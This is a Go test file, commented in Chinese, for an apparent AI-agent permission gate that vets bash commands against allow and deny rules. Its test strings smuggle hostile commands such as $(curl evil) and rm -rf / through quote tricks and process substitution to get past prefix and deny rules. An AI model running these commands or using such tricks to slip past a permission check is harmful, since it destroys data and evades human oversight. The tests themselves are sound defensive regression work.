package permgate

import (
	"context"
	"testing"
)

// TestHasCommandSubstitutionQuoteAndProcSubst #284/#285 扫描口径回归：
// 双引号内单引号不得卡死单引号状态；引号外进程替换计入，引号内为字面。
func TestHasCommandSubstitutionQuoteAndProcSubst(t *testing.T) {
	cases := []struct {
		seg  string
		want bool
		why  string
	}{
		{`git status " '" $(curl evil) " '"`, true, "双引号内单引号不得让 $( 隐身（#284）"},
		{`git status " '" $(curl evil)`, true, "双引号内单引号后紧跟替换面（#284）"},
		{`echo "a ' b $(x)"`, true, "双引号内单引号后双引号内 $( 仍计数（#284）"},
		{`echo 'a " b $(x)'`, false, "单引号内双引号不改变字面区（#284）"},
		{`echo "a ' b"`, false, "双引号内单引号是字面，无替换面"},
		{`cat <(rm -rf /)`, true, "引号外输入进程替换（#285）"},
		{`tee /tmp/x >(rm -rf /)`, true, "引号外输出进程替换（#285）"},
		{`cat "<(rm -rf /)"`, false, "双引号内 <( 是字面（#285）"},
		{`cat '<(rm -rf /)'`, false, "单引号内 <( 是字面（#285）"},
		{`cat \<(rm -rf /)`, false, "反斜杠转义 < 为字面（#285）"},
	}
	for _, c := range cases {
		if got := hasCommandSubstitution(c.seg); got != c.want {
			t.Errorf("hasCommandSubstitution(%q) = %v, want %v（%s）", c.seg, got, c.want, c.why)
		}
	}
}

// TestDoubleQuoteDesyncNoLongerAllows #284 端到端：allow 前缀与 deny+yolo 都不得被绕过。
func TestDoubleQuoteDesyncNoLongerAllows(t *testing.T) {
	cmd := `git status " '" $(curl evil) " '"`

	allowSvc := &Service{
		ProjectRules: Ruleset{Allow: []Rule{{ToolName: "bash", Content: "git status:*"}}},
	}
	if d := allowSvc.Check(context.Background(), "bash", cmd, ModeDefault, Capability{}); d.Behavior == Allow {
		t.Errorf("allow 绕过：命令替换搭 git status:* 前缀车放行: %+v", d)
	}

	denySvc := &Service{
		ProjectRules: Ruleset{Deny: []Rule{{ToolName: "bash", Content: "curl:*"}}},
	}
	if d := denySvc.Check(context.Background(), "bash", cmd, ModeYolo, Capability{}); d.Behavior != Deny {
		t.Errorf("deny 绕过：含 $(curl evil) 的段在 yolo 下应 Deny，实得 %+v", d)
	}

	// 对照：真字面单引号内的 $( 不执行，allow 正常放行。
	okSvc := &Service{
		ProjectRules: Ruleset{Allow: []Rule{{ToolName: "bash", Content: "echo:*"}}},
	}
	if d := okSvc.Check(context.Background(), "bash", `echo '$(safe literal)'`, ModeDefault, Capability{}); d.Behavior != Allow {
		t.Errorf("对照组失真：单引号字面 $() 被误拦 %s", d.Behavior)
	}
}

// TestProcessSubstitutionDenyCovered #285 端到端：引号外进程替换在 deny/ask 侧
// 视为命中（yolo 下 deny 仍是最后一道硬闸）。
func TestProcessSubstitutionDenyCovered(t *testing.T) {
	svc := &Service{
		ProjectRules: Ruleset{Deny: []Rule{{ToolName: "bash", Content: "rm -rf:*"}}},
	}
	for _, cmd := range []string{
		`cat <(rm -rf /)`,
		`tee /tmp/x >(rm -rf /)`,
		`cat $(rm -rf /)`, // 对照：$() 形式本就在覆盖内
	} {
		d := svc.Check(context.Background(), "bash", cmd, ModeYolo, Capability{})
		if d.Behavior != Deny {
			t.Errorf("命令 %q 在 yolo + deny 规则下应 Deny，实得 %+v", cmd, d)
		}
	}
}
